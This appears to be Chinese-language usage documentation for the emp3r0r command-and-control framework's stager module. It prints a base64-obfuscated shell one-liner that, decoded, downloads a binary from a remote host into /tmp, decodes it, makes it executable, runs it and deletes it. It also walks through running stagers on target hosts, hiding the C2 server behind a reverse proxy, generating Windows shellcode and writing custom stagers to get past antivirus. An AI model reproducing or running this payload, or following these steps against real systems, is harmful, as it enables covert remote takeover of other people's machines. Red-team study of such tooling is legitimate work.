# 简介

Stager 可以是一个 shell 命令一行或一个小脚本代码，能够在目标主机上轻松执行。执行后，会下载并启动一个（混淆的）agent 二进制文件。

对于 Linux 主机，一种常见的 stager 类型如下所示：

```bash
echo 'ZCgpIHsKd2dldCAtcSAiJDEiIC1PLXx8Y3VybCAtZmtzTCAiJDEifHxweXRob24gLWMgImltcG9ydCB1cmxsaWI7dT11cmxsaWIudXJsb3BlbignJHsxfScpO3ByaW50KHUucmVhZCgpKTsifHxweXRob24gLWMgImltcG9ydCB1cmxsaWIucmVxdWVzdDtpbXBvcnQgc3lzO3U9dXJsbGliLnJlcXVlc3QudXJsb3BlbignJDEnKTtzeXMuc3Rkb3V0LmJ1ZmZlci53cml0ZSh1LnJlYWQoKSk7Inx8cGVybCAtZSAidXNlIExXUDo6U2ltcGxlO1wkcmVzcD1nZXQoXCIkezF9XCIpO3ByaW50KFwkcmVzcCk7Igp9CmQgJ2h0dHA6Ly9lbXAzcjByLmptMzMtbmcuY29tOjI1MDQyJz4vdG1wL1p1JiZiYXNlNjQgLWQgPC90bXAvWnU+L3RtcC9adWtXU0VmSlVwR3NBbG5aeE9qQ0lmCmNobW9kICt4IC90bXAvWnVrV1NFZkpVcEdzQWxuWnhPakNJZgovdG1wL1p1a1dTRWZKVXBHc0Fsblp4T2pDSWYKcm0gLWYgL3RtcC9adSo=' | base64 -d | sh
```

# 如何使用

**注意**：避免使用内置的简单 stager，因为它可能暴露你的 C2 服务器。计划推出一个专用的监听器，或者你可以使用 Metasploit 自定义 stager 来提供 agent shellcode。

1. 在 `emp3r0r` 控制台中，输入 `use gen_agent` 来构建你需要的 agent 二进制文件。

2. 生成 agent 后，输入 `use stager` 进入 stager 模块。你将被提示选择一个 `type`。目前，推荐使用 `bash`，它会下载并执行指定的 agent 二进制文件。

3. 这里有几点重要的说明：
   - stager 需要一个 URL 来下载混淆后的 agent 二进制文件，这个文件已经通过随机 HTTP 端口在服务器上提供。
   - 你可以创建一个 URL，例如 `http://some_domain.com/some_path`，该 URL 应该反向代理到 `http://c2_host:port`。当请求该 URL 时，将返回 agent 二进制文件。

4. 在目标主机上运行生成的 shell 命令或其他类型的 stager，并等待 agent 呼叫主机。

# emp3r0r 的 Shellcode

emp3r0r 会自动生成 Windows agent 二进制文件的 shellcode，使用的是 [[donut](https://github.com/TheWover/donut)](https://github.com/TheWover/donut)。

## Metasploit 自定义 Stager

阅读 [[这篇文章](https://medium.com/@nickswink7/red-teaming-tactics-unlocking-the-power-of-custom-staged-payloads-w-metasploit-d3db71567572)](https://medium.com/@nickswink7/red-teaming-tactics-unlocking-the-power-of-custom-staged-payloads-w-metasploit-d3db71567572)，了解如何使用 Metasploit 来提供 emp3r0r 的 agent shellcode。

## 自定义 Stager

你也可以根据需要编写自己的 stager，例如，你可以编写一个 C# 程序来下载并加载 emp3r0r 的 shellcode。这为你提供了在防病毒绕过方面的灵活性。